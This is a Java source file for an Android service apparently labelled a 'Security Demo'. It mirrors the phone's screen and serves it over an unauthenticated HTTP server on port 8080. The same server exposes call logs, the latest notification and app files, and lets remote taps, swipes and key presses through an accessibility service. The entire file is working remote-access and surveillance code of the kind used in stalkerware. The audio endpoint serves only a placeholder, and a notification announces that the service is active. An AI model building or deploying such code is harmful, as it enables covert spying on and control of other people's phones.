package com.demo.securitydemo;

import android.accessibilityservice.AccessibilityService;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.IBinder;
import android.provider.CallLog;
import android.util.DisplayMetrics;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.URLDecoder;
import java.nio.ByteBuffer;
import java.util.concurrent.atomic.AtomicReference;

public class DemoService extends Service {
    public static final String ACTION_START = "START_DEMO";
    public static int lastResultCode = 0;
    public static Intent lastResultData = null;

    private static final String CHANNEL_ID = "demo_channel";
    private static final int PORT = 8080;

    private MediaProjection projection;
    private VirtualDisplay vdisplay;
    private ImageReader reader;
    private final AtomicReference<byte[]> latestJpeg = new AtomicReference<>();
    private volatile boolean running = true;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        createChannel();
        Notification n = buildNotification();
        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(1, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
        } else {
            startForeground(1, n);
        }

        if (intent != null && ACTION_START.equals(intent.getAction()) && projection == null) {
            if (lastResultData == null) return START_STICKY;

            MediaProjectionManager mgr =
                    (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            projection = mgr.getMediaProjection(lastResultCode, lastResultData);

            projection.registerCallback(new MediaProjection.Callback() {
                @Override public void onStop() { stopSelf(); }
            }, null);

            DisplayMetrics dm = getResources().getDisplayMetrics();
            int w = dm.widthPixels, h = dm.heightPixels, dpi = dm.densityDpi;

            reader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 2);
            vdisplay = projection.createVirtualDisplay(
                    "demo-screen", w, h, dpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    reader.getSurface(), null, null);

            reader.setOnImageAvailableListener(r -> {
                Image img = r.acquireLatestImage();
                if (img == null) return;
                try {
                    byte[] jpg = imageToJpeg(img);
                    if (jpg != null) latestJpeg.set(jpg);
                } catch (Exception ignored) {
                } finally {
                    img.close();
                }
            }, null);

            ensureSampleAudio();
            startHttpServer();
        }
        return START_STICKY;
    }

    private void ensureSampleAudio() {
        try {
            File f = new File(getExternalFilesDir(null), "dummy_call.m4a");
            if (!f.exists()) {
                try (FileOutputStream fos = new FileOutputStream(f)) {
                    fos.write("DEMO_AUDIO_FILE".getBytes());
                }
            }
        } catch (Exception ignored) {}
    }

    private byte[] imageToJpeg(Image image) {
        Image.Plane plane = image.getPlanes()[0];
        ByteBuffer buffer = plane.getBuffer();
        int pixelStride = plane.getPixelStride();
        int rowStride = plane.getRowStride();
        int rowPadding = rowStride - pixelStride * image.getWidth();
        int bitmapWidth = image.getWidth() + rowPadding / pixelStride;

        Bitmap bitmap = Bitmap.createBitmap(bitmapWidth, image.getHeight(), Bitmap.Config.ARGB_8888);
        bitmap.copyPixelsFromBuffer(buffer);

        Bitmap cropped = Bitmap.createBitmap(bitmap, 0, 0, image.getWidth(), image.getHeight());
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        cropped.compress(Bitmap.CompressFormat.JPEG, 40, baos);

        bitmap.recycle();
        if (cropped != bitmap) cropped.recycle();
        return baos.toByteArray();
    }

    private void startHttpServer() {
        new Thread(() -> {
            try (ServerSocket ss = new ServerSocket(PORT)) {
                while (running) {
                    Socket s = ss.accept();
                    new Thread(() -> handleClient(s)).start();
                }
            } catch (Exception ignored) {}
        }).start();
    }

    private void sendOk(OutputStream out, String body) throws Exception {
        byte[] b = body.getBytes();
        out.write(("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nConnection: close\r\n" +
                "Content-Length: " + b.length + "\r\n\r\n").getBytes());
        out.write(b);
    }

    private void handleClient(Socket s) {
        try {
            BufferedReader in = new BufferedReader(new InputStreamReader(s.getInputStream()));
            String line = in.readLine();
            if (line == null) { s.close(); return; }

            String path = line.split(" ")[1];
            OutputStream out = s.getOutputStream();

            if (path.equals("/frame")) {
                byte[] jpg = latestJpeg.get();
                if (jpg == null) jpg = new byte[0];
                out.write(("HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\n" +
                        "Cache-Control: no-store\r\nConnection: close\r\nContent-Length: " +
                        jpg.length + "\r\n\r\n").getBytes());
                out.write(jpg);
            } else if (path.equals("/screenshot.jpg")) {
                byte[] jpg = latestJpeg.get();
                if (jpg == null) jpg = new byte[0];
                out.write(("HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\n" +
                        "Content-Disposition: attachment; filename=\"screenshot.jpg\"\r\n" +
                        "Connection: close\r\nContent-Length: " + jpg.length + "\r\n\r\n").getBytes());
                out.write(jpg);
            } else if (path.startsWith("/file")) {
                String name = "dummy_call.m4a";
                if (path.contains("?")) {
                    for (String kv : path.split("\\?")[1].split("&")) {
                        String[] p = kv.split("=");
                        if (p.length == 2 && p[0].equals("name")) {
                            name = URLDecoder.decode(p[1], "UTF-8");
                        }
                    }
                }
                File dir = getExternalFilesDir(null);
                File f = new File(dir, name);
                if (!f.getCanonicalPath().startsWith(dir.getCanonicalPath() + File.separator) || !f.exists()) {
                    out.write("HTTP/1.1 404 Not Found\r\nConnection: close\r\n\r\n".getBytes());
                } else {
                    byte[] data = readAll(f);
                    out.write(("HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n" +
                            "Content-Disposition: attachment; filename=\"" + name + "\"\r\n" +
                            "Connection: close\r\nContent-Length: " + data.length + "\r\n\r\n").getBytes());
                    out.write(data);
                }
            } else if (path.startsWith("/audio")) {
                File dir = getExternalFilesDir(null);
                File f = new File(dir, "dummy_call.m4a");
                byte[] data = f.exists() ? readAll(f) : new byte[0];
                out.write(("HTTP/1.1 200 OK\r\nContent-Type: audio/mp4\r\nConnection: close\r\n" +
                        "Content-Length: " + data.length + "\r\n\r\n").getBytes());
                out.write(data);
            } else if (path.equals("/notif")) {
                sendOk(out, DemoNotificationListener.lastNotification);
            } else if (path.equals("/calls")) {
                sendOk(out, getCallLogsJson());
            } else if (path.startsWith("/tap")) {
                try {
                    String q = path.contains("?") ? path.split("\\?")[1] : "";
                    float x = 0, y = 0;
                    for (String kv : q.split("&")) {
                        String[] p = kv.split("=");
                        if (p.length == 2 && p[0].equals("x")) x = Float.parseFloat(p[1]);
                        if (p.length == 2 && p[0].equals("y")) y = Float.parseFloat(p[1]);
                    }
                    TapService.tap(x, y);
                } catch (Exception ignored) {}
                sendOk(out, "OK");
            } else if (path.startsWith("/swipe")) {
                try {
                    String q = path.contains("?") ? path.split("\\?")[1] : "";
                    float x1 = 0, y1 = 0, x2 = 0, y2 = 0;
                    for (String kv : q.split("&")) {
                        String[] p = kv.split("=");
                        if (p.length != 2) continue;
                        if (p[0].equals("x1")) x1 = Float.parseFloat(p[1]);
                        if (p[0].equals("y1")) y1 = Float.parseFloat(p[1]);
                        if (p[0].equals("x2")) x2 = Float.parseFloat(p[1]);
                        if (p[0].equals("y2")) y2 = Float.parseFloat(p[1]);
                    }
                    TapService.swipe(x1, y1, x2, y2);
                } catch (Exception ignored) {}
                sendOk(out, "OK");
            } else if (path.startsWith("/key")) {
                String act = "";
                if (path.contains("action=")) act = path.substring(path.indexOf("action=") + 7);
                if (act.equals("back")) TapService.global(AccessibilityService.GLOBAL_ACTION_BACK);
                else if (act.equals("home")) TapService.global(AccessibilityService.GLOBAL_ACTION_HOME);
                else if (act.equals("recents")) TapService.global(AccessibilityService.GLOBAL_ACTION_RECENTS);
                else if (act.equals("notif")) TapService.global(AccessibilityService.GLOBAL_ACTION_NOTIFICATIONS);
                else if (act.equals("lock") && Build.VERSION.SDK_INT >= 28)
                    TapService.global(AccessibilityService.GLOBAL_ACTION_LOCK_SCREEN);
                sendOk(out, "OK");
            } else {
                String html = "<html><head><meta name='viewport' content='width=device-width,initial-scale=1'>" +
                        "<style>body{margin:0;background:#000;color:#fff;font-family:sans-serif}" +
                        ".bar{display:flex;flex-wrap:wrap;gap:4px;padding:6px;background:#222}" +
                        ".bar button,.bar a{flex:1;padding:6px;font-size:12px;text-align:center;color:#fff;background:#333;text-decoration:none;border:0;border-radius:4px}" +
                        "img{width:100vw;display:block;touch-action:manipulation}</style></head><body>" +
                        "<div class='bar'>" +
                        "<button onclick=\"fetch('/key?action=back')\">Back</button>" +
                        "<button onclick=\"fetch('/key?action=home')\">Home</button>" +
                        "<button onclick=\"fetch('/key?action=recents')\">Recents</button>" +
                        "<button onclick=\"fetch('/key?action=notif')\">Notif</button>" +
                        "<button onclick=\"fetch('/key?action=lock')\">Lock</button>" +
                        "</div>" +
                        "<div class='bar'>" +
                        "<a href='/screenshot.jpg'>Save Screenshot</a>" +
                        "<a href='/file?name=dummy_call.m4a'>Download Audio</a>" +
                        "<a href='/calls' target='_blank'>Call Logs</a>" +
                        "<a href='/notif' target='_blank'>Last Notification</a>" +
                        "</div>" +
                        "<div style='padding:4px'><audio controls src='/audio' style='width:100%'></audio></div>" +
                        "<img id='i' src='/frame'>" +
                        "<script>" +
                        "const img=document.getElementById('i');" +
                        "setInterval(()=>{img.src='/frame?'+Date.now()},700);" +
                        "img.addEventListener('click',e=>{" +
                        " const r=img.getBoundingClientRect();" +
                        " const x=Math.round((e.clientX-r.left)/r.width*img.naturalWidth);" +
                        " const y=Math.round((e.clientY-r.top)/r.height*img.naturalHeight);" +
                        " fetch('/tap?x='+x+'&y='+y);" +
                        "});" +
                        "</script></body></html>";
                byte[] b = html.getBytes();
                out.write(("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nConnection: close\r\n" +
                        "Content-Length: " + b.length + "\r\n\r\n").getBytes());
                out.write(b);
            }

            out.flush();
            s.close();
        } catch (Exception ignored) {}
    }

    private byte[] readAll(File f) throws Exception {
        try (InputStream is = new java.io.FileInputStream(f);
             ByteArrayOutputStream bos = new ByteArrayOutputStream()) {
            byte[] buf = new byte[8192];
            int n;
            while ((n = is.read(buf)) > 0) bos.write(buf, 0, n);
            return bos.toByteArray();
        }
    }

    private String getCallLogsJson() {
        StringBuilder sb = new StringBuilder("[");
        Cursor c = null;
        try {
            c = getContentResolver().query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.TYPE,
                            CallLog.Calls.DATE, CallLog.Calls.DURATION},
                    null, null, CallLog.Calls.DATE + " DESC LIMIT 30");
            boolean first = true;
            while (c != null && c.moveToNext()) {
                if (!first) sb.append(",");
                first = false;
                sb.append("{\"number\":\"").append(c.getString(0))
                  .append("\",\"type\":").append(c.getInt(1))
                  .append(",\"date\":").append(c.getLong(2))
                  .append(",\"duration\":").append(c.getLong(3)).append("}");
            }
        } catch (Exception e) {
            sb.append("{\"error\":\"READ_CALL_LOG permission or no access\"}");
        } finally {
            if (c != null) c.close();
        }
        sb.append("]");
        return sb.toString();
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, "Security Demo", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        Notification.Builder b = (Build.VERSION.SDK_INT >= 26)
                ? new Notification.Builder(this, CHANNEL_ID)
                : new Notification.Builder(this);
        return b.setContentTitle("Security Demo ACTIVE")
                .setContentText("Screen + controls active on port 8080 (TEST)")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setOngoing(true)
                .build();
    }

    @Override
    public void onDestroy() {
        running = false;
        if (vdisplay != null) vdisplay.release();
        if (projection != null) projection.stop();
        if (reader != null) reader.close();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
